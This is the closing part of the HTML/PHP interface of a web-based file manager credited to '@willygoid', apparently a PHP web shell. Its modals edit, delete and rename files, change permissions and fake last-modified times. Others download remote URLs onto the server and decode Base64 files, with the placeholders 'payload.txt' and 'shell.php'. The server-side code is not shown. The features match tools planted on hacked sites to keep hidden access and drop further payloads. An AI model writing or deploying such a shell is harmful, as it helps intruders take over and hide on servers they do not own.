<div class="bg-white p-4 w-1/2 rounded"><h2 class="text-xl mb-2">✏️ Edit: <span class="edit-filename text-blue-600"></span></h2><form method="post"><input type="hidden" name="ef"><textarea name="ec" class="w-full h-96 border mb-2 font-mono"></textarea><div class="flex justify-between"><button class="bg-green-500 text-white px-4 py-1 rounded">💾 Save</button><button type="button" class="close bg-gray-300 px-4 py-1 rounded">❌ Close</button></div></form></div></div>

<div id="deleteModal" class="modal fixed inset-0 bg-gray-800 bg-opacity-75 hidden flex items-center justify-center">
<div class="bg-white p-4 rounded"><form method="post"><p>Delete <span class="font-bold"></span> ?</p><input type="hidden" name="d"><div class="flex justify-between mt-2"><button class="bg-red-500 text-white px-4 py-1 rounded">🗑️ Delete</button><button type="button" class="close bg-gray-300 px-4 py-1 rounded">❌ Cancel</button></div></form></div></div>

<div id="renameModal" class="modal fixed inset-0 bg-gray-800 bg-opacity-75 hidden flex items-center justify-center">
<div class="bg-white p-4 rounded"><form method="post"><input type="hidden" name="rf"><p>New name:</p><input name="rt" class="border px-2 mb-2"><div class="flex justify-between"><button class="bg-green-500 text-white px-4 py-1 rounded">↩️ Rename</button><button type="button" class="close bg-gray-300 px-4 py-1 rounded">❌ Cancel</button></div></form></div></div>

<div id="newFileModal" class="modal fixed inset-0 bg-gray-800 bg-opacity-75 hidden flex items-center justify-center">
<div class="bg-white p-4 rounded"><form method="post"><p>File name:</p><input name="nfile" class="border px-2 mb-2"><div class="flex justify-between"><button class="bg-green-500 text-white px-4 py-1 rounded">📄 Create</button><button type="button" class="close bg-gray-300 px-4 py-1 rounded">❌ Cancel</button></div></form></div></div>

<div id="newFolderModal" class="modal fixed inset-0 bg-gray-800 bg-opacity-75 hidden flex items-center justify-center">
<div class="bg-white p-4 rounded"><form method="post"><p>Folder name:</p><input name="nf" class="border px-2 mb-2"><div class="flex justify-between"><button class="bg-green-500 text-white px-4 py-1 rounded">📁 Create</button><button type="button" class="close bg-gray-300 px-4 py-1 rounded">❌ Cancel</button></div></form></div></div>

<div id="mtimeModal" class="modal fixed inset-0 bg-gray-800 bg-opacity-75 hidden flex items-center justify-center">
<div class="bg-white p-4 rounded"><form method="post"><input type="hidden" name="um"><p>Edit Last Modified of <span class="font-bold"></span>:</p><input type="datetime-local" name="umv" class="border px-2 mb-2"><div class="flex justify-between"><button class="bg-green-500 text-white px-4 py-1 rounded">⏰ Update</button><button type="button" class="close bg-gray-300 px-4 py-1 rounded">❌ Cancel</button></div></form></div></div>

<div id="downloaderModal" class="modal fixed inset-0 bg-gray-800 bg-opacity-75 hidden flex items-center justify-center">
<div class="bg-white p-4 rounded"><form method="post"><p>URL Source:</p><input name="du" class="border px-2 mb-2 w-full"><p>Output Name:</p><input name="on" class="border px-2 mb-2 w-full"><p>Method:</p><select name="dm" class="border px-2 mb-2 w-full"><option value="fgc">file_get_contents</option><option value="cu">cURL</option><option value="fo">fopen</option><option value="cp">copy</option><option value="sc">stream_context</option></select><div class="flex justify-between"><button class="bg-purple-500 text-white px-4 py-1 rounded">⬇️ Download</button><button type="button" class="close bg-gray-300 px-4 py-1 rounded">❌ Cancel</button></div></form></div></div>

<div id="permModal" class="modal fixed inset-0 bg-gray-800 bg-opacity-75 hidden flex items-center justify-center">
<div class="bg-white p-4 rounded"><form method="post"><input type="hidden" name="up"><p>Edit Permission of <span class="font-bold"></span>:</p><input name="uv" class="border px-2 mb-2" placeholder="e.g. 755"><div class="flex justify-between"><button class="bg-green-500 text-white px-4 py-1 rounded">🔧 Update</button><button type="button" class="close bg-gray-300 px-4 py-1 rounded">❌ Cancel</button></div></form></div></div>

<div id="decoderModal" class="modal fixed inset-0 bg-gray-800 bg-opacity-75 hidden flex items-center justify-center">
<div class="bg-white p-4 rounded"><form method="post"><p>Base64 File (.txt):</p><input name="dec_src" class="border px-2 mb-2 w-full" placeholder="payload.txt"><p>Save As:</p><input name="dec_dst" class="border px-2 mb-2 w-full" placeholder="shell.php"><div class="flex justify-between"><button class="bg-blue-500 text-white px-4 py-1 rounded">🔓 Decode</button><button type="button" class="close bg-gray-300 px-4 py-1 rounded">❌ Cancel</button></div></form></div></div>

<?php if(isset($_SESSION['msg'])): ?>
<script>toastr.options = { "closeButton": true, "progressBar": true, "positionClass":"toast-top-right"};toastr.<?php echo $_SESSION['msg_type']=='error'?'error':'success'; ?>("<?php echo addslashes($_SESSION['msg']); ?>");</script>
<?php unset($_SESSION['msg'],$_SESSION['msg_type']); endif; ?>

<?php endif;?>

<footer class="container mx-auto p-4">
      <div class="flex flex-col sm:flex-row justify-between items-center pt-4 border-t border-gray-300">
        <div class="flex-grow lg:w-1/2 text-gray-600"><p class="text-gray-700">Copyleft <?php echo date('Y'); ?> @willygoid</p></div>
        <div class="flex-grow lg:w-1/2 text-gray-600 text-right"><p class="font-bold"> <button type="button" id="toggleTheme" class="bg-gray-800 text-white px-2 py-1 rounded">🌙 Dark</button> v<?php echo APP_VER; ?></p></div>
      </div>
</footer>
<script>
$(function(){
  $('#toggleTheme').click(function(){
    $('body').toggleClass('dark bg-gray-900 text-gray-100');
    if($('body').hasClass('dark')) $(this).text('☀️ Light').removeClass('bg-gray-800').addClass('bg-yellow-500');
    else $(this).text('🌙 Dark').removeClass('bg-yellow-500').addClass('bg-gray-800');
    if($('body').hasClass('dark')) localStorage.setItem('theme','dark'); else localStorage.setItem('theme','light');
  });
  if(localStorage.getItem('theme')==='dark'){
    $('body').addClass('dark bg-gray-900 text-gray-100');
    $('#toggleTheme').text('☀️ Light').removeClass('bg-gray-800').addClass('bg-yellow-500');
  }
});
</script>
</body></html>
